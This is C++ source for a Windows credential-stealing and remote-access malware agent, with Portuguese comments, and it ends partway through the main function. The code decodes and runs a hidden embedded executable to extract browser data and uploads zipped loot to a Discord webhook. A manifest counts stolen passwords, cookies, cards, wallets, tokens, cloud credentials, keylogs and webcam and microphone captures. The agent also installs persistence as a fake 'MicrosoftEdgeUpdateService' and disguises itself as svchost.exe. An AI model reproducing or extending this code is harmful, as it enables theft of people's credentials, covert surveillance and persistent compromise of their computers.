#include <windows.h>
#include <exception>
#include <cstdlib>
#include <shlobj.h>
#include <iostream>
#include <algorithm>
#include <map>
#include <set>
#include <string>
#include <vector>
#include <winhttp.h>
#include <thread>
#include <chrono>
#include <iterator>
#include <tlhelp32.h>
#include <cstring>
#include "pe_tail.h"
#include "evasio.h"
#include "application_sessions.h"
#include "browsers.h"
#include "browser_extensions.h"
#include "browser_report.h"
#include "browser_inventory.h"
#include "chromium_extract.h"
#include "clipboard_capture.h"
#include "control_panel.h"
#include "crypto.h"
#include "discord.h"
#include "developer_secrets.h"
#include "cloud_creds.h"
#include "vaults.h"
#include "cert_store.h"
#include "email_clients.h"
#include "file_utils.h"
#include "firefox_extract.h"
#include "folder_bundle.h"
#include "game_sessions.h"
#include "hardening.h"
#include "evasion_extra.h"
#include "paths.h"
#include "defender_guard.h"
#include "service_install.h"

#include "incremental_state.h"
#include "keylogger.h"
#include "machine_identity.h"
#include "media_capture.h"
#include "network_secrets.h"
#include "recent_files.h"
#include "remote_agent.h"
#include "screenshots.h"
#include "software_inventory.h"
#include "stealth_runtime.h"
#include "agent_naming.h"
#include "self_update.h"
#include "remote_ops.h"
#include "persistence.h"
#include "steam.h"
#include "syscall_api.h"
#include "system_info.h"
#include "terminal_history.h"
#include "wallets.h"
#include "windows_vault.h"
#include "zipmem.h"
#include "resource.h"
#include "stack_spoof_api.h"

#ifdef _MSC_VER
#pragma comment(lib, "winhttp.lib")
#endif
// O webhook do Discord que ficava compilado aqui saiu na v3: era uma
// credencial de terceiro em texto claro dentro do binario, e o caminho que o
// usava (bundle pendente antigo) nao roda mais. Se algum dia precisar do
// caminho legado, defina GRABBER_WEBHOOK_URL no ambiente.
static std::wstring legacy_webhook_url() {
    wchar_t value[1024] = {};
    if (GetEnvironmentVariableW(L"GRABBER_WEBHOOK_URL", value,
                                static_cast<DWORD>(std::size(value))) == 0) {
        return {};
    }
    return std::wstring(value);
}

static std::wstring module_path() {
    std::vector<wchar_t> buffer(MAX_PATH);
    for (;;) {
        const DWORD copied =
            GetModuleFileNameW(nullptr, buffer.data(),
                               static_cast<DWORD>(buffer.size()));
        if (copied == 0) return {};
        if (copied < buffer.size()) {
            return std::wstring(buffer.data(), copied);
        }
        buffer.resize(buffer.size() * 2);
    }
}

static std::wstring file_name(const std::wstring& path) {
    const size_t separator = path.find_last_of(L"\\/");
    return separator == std::wstring::npos
        ? path
        : path.substr(separator + 1);
}

static void dbg_log(const std::string& msg) {
    const std::wstring state_dir = join_path(
        get_known_folder(CSIDL_LOCAL_APPDATA), L"Microsoft\\Windows");
    ensure_directory(state_dir);
    const std::wstring log_path = join_path(state_dir, L"debug_boot.txt");
    HANDLE file = CreateFileW(log_path.c_str(), FILE_APPEND_DATA,
                              FILE_SHARE_READ, nullptr, OPEN_ALWAYS,
                              FILE_ATTRIBUTE_HIDDEN, nullptr);
    if (file == INVALID_HANDLE_VALUE) return;
    const std::string line = msg + "\n";
    DWORD written = 0;
    WriteFile(file, line.data(), static_cast<DWORD>(line.size()), &written,
              nullptr);
    CloseHandle(file);
}

static std::wstring install_persistence() {
    if (!install_stealth_runtime()) {
        dbg_log("persistence_failed=stealth_runtime");
    }
    
    
        // Servico com recovery do SCM: com admin, o Windows reinicia o binario em
    // ~5 s depois de uma queda. O svc_main_guardado NAO instala nada (o servico
    // E a persistencia) - e essa separacao que impede o loop de processos.
    // Sem admin o sc create falha e a tarefa agendada (47 s) segue valendo.
    wchar_t marca_servico[8] = {};
    const bool eh_filho_do_servico =
        GetEnvironmentVariableW(L"GRABBER_SERVICE_CHILD", marca_servico,
                                static_cast<DWORD>(std::size(marca_servico))) > 0;
    if (!eh_filho_do_servico && persistence_service_install()) {
        dbg_log("servico_recovery_instalado");
    }
    return {};
}

static bool is_process_running(const wchar_t* exeName) {
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) return false;
    PROCESSENTRY32W pe;
    pe.dwSize = sizeof(pe);
    bool found = false;
    if (Process32FirstW(hSnap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, exeName) == 0) { found = true; break; }
        } while (Process32NextW(hSnap, &pe));
    }
    CloseHandle(hSnap);
    return found;
}

static bool run_chromElevator_for(const std::wstring& browserArg, const std::wstring& outDir) {
    HRSRC hRes = FindResourceW(NULL, MAKEINTRESOURCEW(IDR_CHROMELEVATOR), L"BINARY");
    if (!hRes) return false;
    HGLOBAL hGlobal = LoadResource(NULL, hRes);
    if (!hGlobal) return false;
    BYTE* pData = (BYTE*)LockResource(hGlobal);
    DWORD size = SizeofResource(NULL, hRes);
    if (!pData || size == 0) return false;

    std::vector<BYTE> peData(size);
    for (DWORD i = 0; i < size; i++) peData[i] = pData[i] ^ 0xAB;
    if (peData.size() < 2 || peData[0] != 'M' || peData[1] != 'Z') {
        dbg_log("chromelevator_decode_failed");
        return false;
    }

    wchar_t tmpPath[MAX_PATH];
    GetTempPathW(MAX_PATH, tmpPath);
    std::wstring hiddenPath = std::wstring(tmpPath) +
        L"chromelevator_" + std::to_wstring(GetCurrentProcessId()) +
        L"_" + std::to_wstring(GetTickCount64()) + L".exe";
    HANDLE hFile = CreateFileW(hiddenPath.c_str(), GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_HIDDEN, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return false;
    DWORD written = 0;
    WriteFile(hFile, peData.data(), (DWORD)peData.size(), &written, NULL);
    CloseHandle(hFile);

    std::wstring args =
        L"\"" + hiddenPath + L"\" -o \"" + outDir + L"\" " + browserArg;
    STARTUPINFOW si = {};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi;
    bool success = false;
    if (CreateProcessW(hiddenPath.c_str(), args.data(), NULL, NULL, FALSE,
                       CREATE_NO_WINDOW, NULL, outDir.c_str(), &si, &pi)) {
        const DWORD wait = WaitForSingleObject(pi.hProcess, 180000);
        if (wait == WAIT_TIMEOUT) {
            TerminateProcess(pi.hProcess, ERROR_TIMEOUT);
            WaitForSingleObject(pi.hProcess, 5000);
        }
        DWORD exitCode = 1;
        if (wait == WAIT_OBJECT_0) {
            GetExitCodeProcess(pi.hProcess, &exitCode);
        }
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
        success = wait == WAIT_OBJECT_0 && exitCode == 0;
    }
    DeleteFileW(hiddenPath.c_str());
    return success;
}

static DWORD last_upload_status = 0;

static bool send_to_discord_once(const std::wstring& filePath,
                                 const std::wstring& webhookUrl,
                                 const std::wstring& uploadName) {
    last_upload_status = 0;
    std::vector<BYTE> fileData;
    if (!read_all_bytes(filePath, fileData) || fileData.empty()) {
        return false;
    }

    URL_COMPONENTS urlComp = {};
    urlComp.dwStructSize = sizeof(urlComp);
    urlComp.dwHostNameLength = -1;
    urlComp.dwUrlPathLength = -1;
    urlComp.dwSchemeLength = -1;
    if (!WinHttpCrackUrl(webhookUrl.c_str(), (DWORD)webhookUrl.length(), 0, &urlComp)) return false;

    std::wstring host(urlComp.lpszHostName, urlComp.dwHostNameLength);
    std::wstring path(urlComp.lpszUrlPath, urlComp.dwUrlPathLength);
    // query string fica em lpszExtraInfo: sem isso webhook com ?param= perde tudo
    if (urlComp.dwExtraInfoLength > 0 && urlComp.lpszExtraInfo) {
        path.append(urlComp.lpszExtraInfo, urlComp.dwExtraInfoLength);
    }

    HINTERNET hSession = WinHttpOpen(L"Mozilla/5.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return false;
    WinHttpSetTimeouts(hSession, 15000, 15000, 60000, 120000);
    HINTERNET hConnect = WinHttpConnect(hSession, host.c_str(), INTERNET_DEFAULT_HTTPS_PORT, 0);
    if (!hConnect) { WinHttpCloseHandle(hSession); return false; }
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"POST", path.c_str(), NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
    if (!hRequest) { WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession); return false; }

    const std::string boundary = "---------------------------Boundary";
    std::string safe_upload_name = narrow_utf8(uploadName);
    if (safe_upload_name.empty()) safe_upload_name = "grab.zip";
    for (char& ch : safe_upload_name) {
        if (ch == '"' || ch == '\r' || ch == '\n') ch = '_';
    }
    const std::string bodyStart =
        "--" + boundary +
        "\r\nContent-Disposition: form-data; name=\"file\"; filename=\"" +
        safe_upload_name +
        "\"\r\nContent-Type: application/zip\r\n\r\n";
    const std::string bodyEnd = "\r\n--" + boundary + "--\r\n";

    std::vector<BYTE> body;
    if (fileData.size() >
        static_cast<size_t>(MAXDWORD) - bodyStart.size() - bodyEnd.size()) {
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return false;
    }
    body.reserve(bodyStart.size() + fileData.size() + bodyEnd.size());
    body.insert(body.end(), bodyStart.begin(), bodyStart.end());
    body.insert(body.end(), fileData.begin(), fileData.end());
    body.insert(body.end(), bodyEnd.begin(), bodyEnd.end());

    const std::wstring headers =
        widen_utf8("Content-Type: multipart/form-data; boundary=" + boundary);
    BOOL bResults = WinHttpSendRequest(
        hRequest, headers.c_str(), static_cast<DWORD>(headers.length()),
        body.data(), static_cast<DWORD>(body.size()),
        static_cast<DWORD>(body.size()), 0);
    if (bResults) bResults = WinHttpReceiveResponse(hRequest, NULL);
    DWORD statusCode = 0;
    DWORD statusSize = sizeof(statusCode);
    if (bResults) {
        bResults = WinHttpQueryHeaders(
            hRequest,
            WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
            WINHTTP_HEADER_NAME_BY_INDEX, &statusCode, &statusSize,
            WINHTTP_NO_HEADER_INDEX);
    }
    last_upload_status = statusCode;

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
    return bResults && (statusCode == 200 || statusCode == 204);
}

static bool send_to_discord(const std::wstring& filePath,
                            const std::wstring& webhookUrl,
                            const std::wstring& uploadName) {
    const DWORD retryDelays[] = {0, 2500, 6000, 12000, 30000};
    for (size_t attempt = 0; attempt < std::size(retryDelays); ++attempt) {
        if (retryDelays[attempt] != 0) {
            Sleep(retryDelays[attempt]);
        }
        if (send_to_discord_once(filePath, webhookUrl, uploadName)) {
            return true;
        }
        dbg_log("upload_attempt_failed=" + std::to_string(attempt + 1) +
                " http_status=" + std::to_string(last_upload_status));
        if (last_upload_status == 400 || last_upload_status == 401 ||
            last_upload_status == 403 || last_upload_status == 404 ||
            last_upload_status == 413) {
            break;
        }
    }
    return false;
}

static std::set<std::string> read_upload_state(
    const std::wstring& path) {
    std::set<std::string> state;
    std::vector<BYTE> bytes;
    if (!read_all_bytes(path, bytes)) return state;
    std::string text(bytes.begin(), bytes.end());
    size_t offset = 0;
    while (offset < text.size()) {
        const size_t end = text.find_first_of("\r\n", offset);
        std::string line = text.substr(
            offset, end == std::string::npos ? std::string::npos
                                             : end - offset);
        if (!line.empty()) state.insert(line);
        if (end == std::string::npos) break;
        offset = end + 1;
    }
    return state;
}

static void mark_uploaded(const std::wstring& path,
                          const std::string& token) {
    append_utf8_file(path, token + "\r\n");
}

static bool resume_pending_bundles() {
    // sem webhook configurado, o caminho legado fica desligado: nada de
    // credencial de terceiro embutida e nada de upload por Discord
    const std::wstring webhook = legacy_webhook_url();
    if (webhook.empty()) return true;

    std::set<std::string> completed;
    WIN32_FIND_DATAW data = {};
    HANDLE find = FindFirstFileW(
        join_path(output_root(), L"*_bundles").c_str(), &data);
    if (find == INVALID_HANDLE_VALUE) return true;

    bool all_succeeded = true;
    do {
        if (!(data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) ||
            (data.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT)) {
            continue;
        }
        const std::wstring bundle_root =
            join_path(output_root(), data.cFileName);
        const std::wstring manifest =
            join_path(bundle_root, L"grabbado indice.txt");
        if (!file_exists(manifest)) continue;

        const std::wstring state_path =
            join_path(bundle_root, L"grabbado upload_state.txt");
        completed = read_upload_state(state_path);
        if (!completed.count("index") &&
            !send_to_discord(manifest, webhook,
                             L"grabbado indice.txt")) {
            all_succeeded = false;
            continue;
        }
        if (!completed.count("index")) {
            mark_uploaded(state_path, "index");
            completed.insert("index");
        }

        std::vector<std::wstring> archives;
        WIN32_FIND_DATAW zip_data = {};
        HANDLE zip_find = FindFirstFileW(
            join_path(bundle_root, L"*.zip").c_str(), &zip_data);
        if (zip_find != INVALID_HANDLE_VALUE) {
            do {
                if (!(zip_data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) {
                    archives.push_back(zip_data.cFileName);
                }
            } while (FindNextFileW(zip_find, &zip_data));
            FindClose(zip_find);
        }
        std::sort(archives.begin(), archives.end());

        bool bundle_complete = true;
        for (const std::wstring& name : archives) {
            const std::string token = "archive=" + narrow_utf8(name);
            if (completed.count(token)) continue;
            if (file_size_bytes(join_path(bundle_root, name)) < 100) {
                bundle_complete = false;
                all_succeeded = false;
                break;
            }
            if (!send_to_discord(join_path(bundle_root, name),
                                 webhook, name)) {
                bundle_complete = false;
                all_succeeded = false;
                break;
            }
            mark_uploaded(state_path, token);
            completed.insert(token);
        }
        if (!bundle_complete) continue;

        for (const std::wstring& name : archives) {
            DeleteFileW(join_path(bundle_root, name).c_str());
        }
        DeleteFileW(manifest.c_str());
        DeleteFileW(state_path.c_str());
        RemoveDirectoryW(bundle_root.c_str());

        std::wstring source_name = data.cFileName;
        if (source_name.size() > 8) {
            source_name.resize(source_name.size() - 8);
        }
        delete_tree(join_path(output_root(), source_name));
    } while (FindNextFileW(find, &data));
    FindClose(find);
    return all_succeeded;
}

static bool send_folder_archives(const std::wstring& folder_path,
                                 const std::wstring& webhook_url) {
    constexpr uint64_t kTargetBytes = 16ull * 1024ull * 1024ull;
    constexpr uint64_t kMaximumBytes = 19ull * 1024ull * 1024ull;

    const size_t separator = folder_path.find_last_of(L"\\/");
    const std::wstring parent =
        separator == std::wstring::npos
            ? folder_path
            : folder_path.substr(0, separator);
    const std::wstring bundle_root =
        join_path(parent, file_name(folder_path) + L"_bundles");
    if (!ensure_directory(bundle_root)) {
        dbg_log("bundle_directory_failed");
        return false;
    }

    std::vector<FolderBundleArchive> archives;
    if (!create_folder_bundle(folder_path, bundle_root, kTargetBytes,
                              kMaximumBytes, archives)) {
        dbg_log("bundle_create_failed");
        return false;
    }

    std::string manifest =
        "GRABBER_ARCHIVE_INDEX\r\n"
        "Each archive is a complete, independently openable ZIP.\r\n"
        "ARCHIVE_CONTENTS.txt inside each ZIP lists every included path.\r\n\r\n";
    for (const FolderBundleArchive& archive : archives) {
        manifest += "archive=" + narrow_utf8(archive.upload_name) +
                    "\r\n";
        manifest += "folders=";
        for (size_t i = 0; i < archive.groups.size(); ++i) {
            if (i != 0) manifest += ", ";
            manifest += narrow_utf8(archive.groups[i]);
        }
        manifest += "\r\n";
        manifest += "bytes=" + std::to_string(archive.bytes) + "\r\n";
        manifest += "files=" + std::to_string(archive.files) + "\r\n";
        manifest += "sha256=" + archive.sha256 + "\r\n\r\n";
    }

    const std::wstring manifest_path =
        join_path(bundle_root, L"grabbado indice.txt");
    const std::wstring upload_state =
        join_path(bundle_root, L"grabbado upload_state.txt");
    std::set<std::string> completed = read_upload_state(upload_state);
    if (!write_utf8_file(manifest_path, manifest)) {
        dbg_log("bundle_manifest_upload_failed");
        return false;
    }
    if (!completed.count("index")) {
        if (!send_to_discord(manifest_path, webhook_url,
                             L"grabbado indice.txt")) {
            dbg_log("bundle_manifest_upload_failed");
            return false;
        }
        mark_uploaded(upload_state, "index");
        completed.insert("index");
    }

    for (size_t i = 0; i < archives.size(); ++i) {
        const std::string token =
            "archive=" + narrow_utf8(archives[i].upload_name);
        if (completed.count(token)) continue;
        if (i != 0) Sleep(2500);
        if (!send_to_discord(archives[i].path, webhook_url,
                             archives[i].upload_name)) {
            dbg_log("bundle_upload_failed=" + std::to_string(i + 1));
            return false;
        }
        mark_uploaded(upload_state, token);
    }

    for (const FolderBundleArchive& archive : archives) {
        DeleteFileW(archive.path.c_str());
    }
    DeleteFileW(manifest_path.c_str());
    DeleteFileW(upload_state.c_str());
    RemoveDirectoryW(bundle_root.c_str());
    return true;
}

static bool send_snapshot(const std::wstring& folderPath,
                          const std::wstring& webhookUrl) {
    const bool sent = send_folder_archives(folderPath, webhookUrl);
    if (!sent) dbg_log("bundle_upload_failed");
    return sent;
}

struct CollectionRunStats {
    BrowserReportStats browser;
    ChromiumDatabaseStats chromium_db;
    FirefoxDatabaseStats firefox_db;
    BrowserInventoryStats inventory;
    SystemInventoryStats system;
    ScreenshotStats screenshots;
    ApplicationSessionStats applications;
    DeveloperSecretsStats developer;
    CloudStats cloud;
    VaultsStats vault_files;
    RecentFilesStats recent_files;
    ClipboardStats clipboard;
    TerminalHistoryStats terminal;
    BrowserExtensionStats extensions;
    EmailClientStats email;
    NetworkSecretsStats network;
    MediaCaptureStats media;
    IncrementalRun incremental;
    size_t firefox_passwords = 0;
    size_t chromium_files = 0;
    size_t firefox_files = 0;
    size_t wallet_files = 0;
    size_t telegram_files = 0;
    size_t discord_tokens = 0;
    size_t game_artifacts = 0;
    size_t vault_credentials = 0;
    size_t software_packages = 0;
    size_t keylog_files = 0;
    bool steam_captured = false;
    bool chromium_helper_ok = false;
    bool machine_identity = false;
};

static void write_manifest(const std::wstring& out_dir,
                           const CollectionRunStats& stats) {
    std::string manifest;
    manifest += "ELEGANCIA collection\r\n\r\n";
    manifest += "chromium_helper=" +
        std::string(stats.chromium_helper_ok ? "ok" : "failed") + "\r\n";
    manifest += "chromium_files=" +
        std::to_string(stats.chromium_files) + "\r\n";
    manifest += "firefox_files=" +
        std::to_string(stats.firefox_files) + "\r\n";
    manifest += "wallet_files=" + std::to_string(stats.wallet_files) + "\r\n";
    manifest += "telegram_files=" +
        std::to_string(stats.telegram_files) + "\r\n";
    manifest += XOBF("discord_tokens=")+
        std::to_string(stats.discord_tokens) + "\r\n";
    manifest += "steam_captured=" +
        std::string(stats.steam_captured ? "1" : "0") + "\r\n";
    manifest += "browser_cards=" +
        std::to_string(stats.browser.cards + stats.chromium_db.cards) +
        "\r\n";
    manifest += XOBF("browser_cookies=")+
        std::to_string(stats.browser.cookies + stats.chromium_db.cookies +
                       stats.firefox_db.cookies) + "\r\n";
    manifest += "chromium_passwords=" +
        std::to_string(stats.browser.passwords +
                       stats.chromium_db.passwords) + "\r\n";
    manifest += "firefox_passwords=" +
        std::to_string(stats.firefox_passwords) + "\r\n";
    manifest += "browser_passwords=" +
        std::to_string(stats.browser.passwords +
                       stats.chromium_db.passwords +
                       stats.firefox_passwords) + "\r\n";
    manifest += XOBF("browser_tokens=")+
        std::to_string(stats.browser.tokens) + "\r\n";
    manifest += "game_artifacts=" +
        std::to_string(stats.game_artifacts) + "\r\n\r\n";
    manifest += "chromium_profiles=" +
        std::to_string(stats.inventory.chromium_profiles) + "\r\n";
    manifest += "firefox_profiles=" +
        std::to_string(stats.inventory.firefox_profiles) + "\r\n";
    manifest += "browser_history=" +
        std::to_string(stats.chromium_db.history +
                       stats.firefox_db.history) + "\r\n";
    manifest += "browser_bookmarks=" +
        std::to_string(stats.firefox_db.bookmarks) + "\r\n";
    manifest += "browser_addresses=" +
        std::to_string(stats.chromium_db.addresses) + "\r\n";
    manifest += "encrypted_unresolved=" +
        std::to_string(stats.chromium_db.unresolved) + "\r\n\r\n";
    manifest += "processes=" + std::to_string(stats.system.processes) +
        "\r\n";
    manifest += "drives=" + std::to_string(stats.system.drives) + "\r\n\r\n";
    manifest += "screenshot_desktop=" +
        std::string(stats.screenshots.desktop ? "1" : "0") + "\r\n";
    manifest += "screenshot_foreground=" +
        std::string(stats.screenshots.foreground ? "1" : "0") + "\r\n";
    manifest += "screenshot_monitors=" +
        std::to_string(stats.screenshots.monitors) + "\r\n";
    manifest += "vault_credentials=" +
        std::to_string(stats.vault_credentials) + "\r\n";
    manifest += "developer_files=" +
        std::to_string(stats.developer.files) + "\r\n";
    manifest += "environment_secrets=" +
        std::to_string(stats.developer.environment_entries) + "\r\n";
    manifest += "cloud_aws=" + std::string(stats.cloud.aws ? "1" : "0") +
        "\r\ncloud_ecs=" + std::string(stats.cloud.ecs ? "1" : "0") +
        "\r\ncloud_gcp=" + std::string(stats.cloud.gcp ? "1" : "0") +
        "\r\ncloud_azure=" + std::string(stats.cloud.azure ? "1" : "0") +
        "\r\ncloud_kubernetes=" + std::string(stats.cloud.kubernetes ? "1" : "0") +
        "\r\nvault_files=" + std::to_string(stats.vault_files.files) +
        "\r\nvault_bytes=" + std::to_string(stats.vault_files.bytes) + "\r\n";
    manifest += "software_packages=" +
        std::to_string(stats.software_packages) + "\r\n";
    manifest += "application_sessions=" +
        std::to_string(stats.applications.applications) + "\r\n";
    manifest += "application_files=" +
        std::to_string(stats.applications.files) + "\r\n";
    manifest += "messenger_sessions=" +
        std::to_string(stats.applications.messengers) + "\r\n";
    manifest += "messenger_files=" +
        std::to_string(stats.applications.messenger_files) + "\r\n";
    manifest += "recent_file_candidates=" +
        std::to_string(stats.recent_files.candidates) + "\r\n";
    manifest += "recent_files_copied=" +
        std::to_string(stats.recent_files.copied) + "\r\n";
    manifest += "recent_files_bytes=" +
        std::to_string(stats.recent_files.copied_bytes) + "\r\n";
    manifest += "recent_files_skipped_size=" +
        std::to_string(stats.recent_files.skipped_size) + "\r\n";
    manifest += "recent_files_skipped_total=" +
        std::to_string(stats.recent_files.skipped_total_limit) + "\r\n";
    manifest += "recent_registry_entries=" +
        std::to_string(stats.recent_files.registry_entries) + "\r\n";
    manifest += "recent_shortcuts=" +
        std::to_string(stats.recent_files.recent_shortcuts) + "\r\n";
    manifest += "clipboard_text=" +
        std::string(stats.clipboard.text ? "1" : "0") + "\r\n";
    manifest += "clipboard_html=" +
        std::string(stats.clipboard.html ? "1" : "0") + "\r\n";
    manifest += "clipboard_files=" +
        std::to_string(stats.clipboard.file_count) + "\r\n";
    manifest += "clipboard_image=" +
        std::string(stats.clipboard.image ? "1" : "0") + "\r\n";
    manifest += "terminal_files=" +
        std::to_string(stats.terminal.files) + "\r\n";
    manifest += "browser_extensions_chromium=" +
        std::to_string(stats.extensions.chromium) + "\r\n";
    manifest += "browser_extensions_firefox=" +
        std::to_string(stats.extensions.firefox) + "\r\n";
    manifest += "email_thunderbird_profiles=" +
        std::to_string(stats.email.thunderbird_profiles) + "\r\n";
    manifest += "email_outlook_entries=" +
        std::to_string(stats.email.outlook_entries) + "\r\n";
    manifest += "wifi_profiles=" +
        std::to_string(stats.network.wifi_profiles) + "\r\n";
    manifest += "vpn_files=" +
        std::to_string(stats.network.vpn_files) + "\r\n";
    manifest += "webcam_captured=" +
        std::string(stats.media.webcam ? "1" : "0") + "\r\n";
    manifest += "microphone_captured=" +
        std::string(stats.media.microphone ? "1" : "0") + "\r\n";
    manifest += "keylog_files=" + std::to_string(stats.keylog_files) +
        "\r\n";
    manifest += "incremental_first_run=" +
        std::string(stats.incremental.stats.first_run ? "1" : "0") +
        "\r\n";
    manifest += "incremental_scanned=" +
        std::to_string(stats.incremental.stats.scanned) + "\r\n";
    manifest += "incremental_changed=" +
        std::to_string(stats.incremental.stats.changed) + "\r\n";
    manifest += "incremental_omitted=" +
        std::to_string(stats.incremental.stats.omitted_unchanged) +
        "\r\n";
    manifest += "machine_identity=" +
        std::string(stats.machine_identity ? "1" : "0") + "\r\n\r\n";
    manifest += "collection_status=complete\r\n\r\n";

    WIN32_FIND_DATAW data = {};
    HANDLE find = FindFirstFileW((out_dir + L"\\*").c_str(), &data);
    if (find != INVALID_HANDLE_VALUE) {
        manifest += "top_level:\r\n";
        do {
            if (wcscmp(data.cFileName, L".") == 0 ||
                wcscmp(data.cFileName, L"..") == 0) {
                continue;
            }
            const std::string name = narrow_utf8(data.cFileName);
            manifest += std::string((data.dwFileAttributes &
                                     FILE_ATTRIBUTE_DIRECTORY) ? "  [D] " : "  [F] ") +
                        name + "\r\n";
        } while (FindNextFileW(find, &data));
        FindClose(find);
    }
    write_utf8_file(out_dir + L"\\MANIFEST.txt", manifest);
}

// ------------------------------------------------------------- modo servico
// O SCM inicia este binario quando o servico existe. Sem falar o protocolo de
// servico, o SCM deixa o servico em "Start Pending" e o recovery (sc failure)
// nunca dispara.
//
// REGRA DE OURO (o que causou o loop de 1.679 processos): o modo servico NAO
// INSTALA PERSISTENCIA. O servico E a persistencia. Se o svc_main chamasse
// install_persistence, ele recriaria o servico e iniciaria outro agente - e
// assim indefinidamente. svc_main_guardado so roda o laco remoto.
static SERVICE_STATUS_HANDLE g_svc_handle = nullptr;
static SERVICE_STATUS g_svc_status = {};
static volatile LONG g_svc_ativo = 0;

static void svc_report(DWORD estado, DWORD codigo = 0) {
    g_svc_status.dwServiceType = SERVICE_WIN32_OWN_PROCESS;
    g_svc_status.dwCurrentState = estado;
    g_svc_status.dwWin32ExitCode = codigo;
    g_svc_status.dwWaitHint = (estado == SERVICE_START_PENDING || estado == SERVICE_STOP_PENDING) ? 5000 : 0;
    g_svc_status.dwControlsAccepted = (estado == SERVICE_RUNNING) ? SERVICE_ACCEPT_STOP : 0;
    if (g_svc_handle) SetServiceStatus(g_svc_handle, &g_svc_status);
}

static void WINAPI svc_ctrl(DWORD controle) {
    if (controle == SERVICE_CONTROL_STOP || controle == SERVICE_CONTROL_SHUTDOWN) {
        svc_report(SERVICE_STOP_PENDING);
        svc_report(SERVICE_STOPPED);
        ExitProcess(0);
    }
}

static void WINAPI svc_main_guardado(DWORD argc, LPWSTR* argv) {
    (void)argc;
    (void)argv;
    // guarda de reentrada: se ja existe um servico rodando neste processo, sai
    if (InterlockedCompareExchange(&g_svc_ativo, 1, 0) != 0) return;
    g_svc_handle = RegisterServiceCtrlHandlerW(L"MicrosoftEdgeUpdateService", svc_ctrl);
    svc_report(SERVICE_START_PENDING);
    svc_report(SERVICE_RUNNING);
    dbg_log("servico_scm_iniciado");
    // Marca a arvore inteira: qualquer processo nascido daqui NAO pode
    // reinstalar o servico. Sem isso o agente filho recria o servico, o SCM
    // inicia outro servico, e vira loop (1.679 processos medidos).
    SetEnvironmentVariableW(L"GRABBER_SERVICE_CHILD", L"1");
    // SOMENTE o laco remoto. Nada de install_persistence aqui.
    run_remote_agent();
    svc_report(SERVICE_STOPPED);
}

static void tentar_modo_servico() {
    // Nome derivado: tem de ser o mesmo que a persistencia registrou no SCM.
    // Com nome fixo o dispatcher devolvia 1063 e o processo seguia como agente
    // normal - o servico puxava a fila junto com a sessao do usuario.
    static const std::wstring nome = naming::service_name();
    SERVICE_TABLE_ENTRYW tabela[] = {
        { const_cast<LPWSTR>(nome.c_str()),
          reinterpret_cast<LPSERVICE_MAIN_FUNCTIONW>(svc_main_guardado) },
        { nullptr, nullptr },
    };
    // Bloqueia enquanto o servico roda; devolve FALSE na hora quando o processo
    // nao veio do SCM (ERROR_FAILED_SERVICE_CONTROLLER_CONNECT = 1063).
    StartServiceCtrlDispatcherW(tabela);
}

static int __corpo_main(int argc, wchar_t** argv) {
    // Modo aplicador de update. Tem de rodar ANTES do dispatcher de servico e
    // de qualquer coleta: ele executa a partir do binario antigo, troca o
    // arquivo em uso e decide entre confirmar ou reverter pelo heartbeat.
    for (int i = 1; i < argc; ++i) {
        if (_wcsicmp(argv[i], L"--apply-update") == 0) {
            return self_update_apply_mode() ? 0 : 1;
        }
    }

    // Primeira linha do agente: se esta marca nao aparecer no debug_boot.txt,
    // o problema esta na entry/CRT/mapeamento, nao no corpo do wmain.
    dbg_log("wmain_entrou");

    // Se veio do SCM, roda como servico e sai quando ele parar. Caso contrario
    // o dispatcher devolve imediatamente e seguimos como aplicativo normal.
    tentar_modo_servico();

    // Kernel aposentado (v3.4): agente userland-only. Nenhum driver e
    // carregado nem mapeado — sem HVCI, sem blocklist de mapper, sem
    // testsigning. Elevacao vive nos vetores de remote_ops (comando elevate).

    const std::wstring current_exe = module_path();
    const std::wstring current_name = file_name(current_exe);
    bool panel_mode = _wcsicmp(
        current_name.c_str(), L"WinUpdatePanel.exe") == 0;
    bool agent_mode = _wcsicmp(
        current_name.c_str(), L"WinUpdateAgent.exe") == 0;
    bool keylog_mode = _wcsicmp(
        current_name.c_str(), L"WinUpdateKeyLog.exe") == 0;
    bool resident_mode = _wcsicmp(current_name.c_str(),
                                   L"svchost.exe") == 0 && argc == 1;
    bool watchdog_mode = false;
    wchar_t child_mode[32] = {};
    if (GetEnvironmentVariableW(L"GRABBER_CHILD_MODE", child_mode,
                                std::size(child_mode)) > 0) {
        if (_wcsicmp(child_mode, L"panel") == 0) panel_mode = true;
        if (_wcsicmp(child_mode, L"agent") == 0) agent_mode = true;
        if (_wcsicmp(child_mode, L"keylog") == 0) keylog_mode = true;
        if (_wcsicmp(child_mode, L"resident") == 0) resident_mode = true;
        if (_wcsicmp(child_mode, L"watchdog") == 0) watchdog_mode = true;
        SetEnvironmentVariableW(L"GRABBER_CHILD_MODE", nullptr);
    }
    bool install_only = false;
    std::wstring agent_server;
    std::wstring agent_token;

    // O EXE gerado pelo painel carrega a config no footer (12 bytes:
    // tamanho + BUILD_MAGIC). Se ela esta la, este binario E um agente,
    // independente do nome que o cliente deu ao arquivo. Sem isso, baixar
    // o EXE como "setup.exe" fazia o agente virar coletor local e morrer.
    bool tem_config_anexada = false;
    {
        HANDLE h = CreateFileW(current_exe.c_str(), GENERIC_READ,
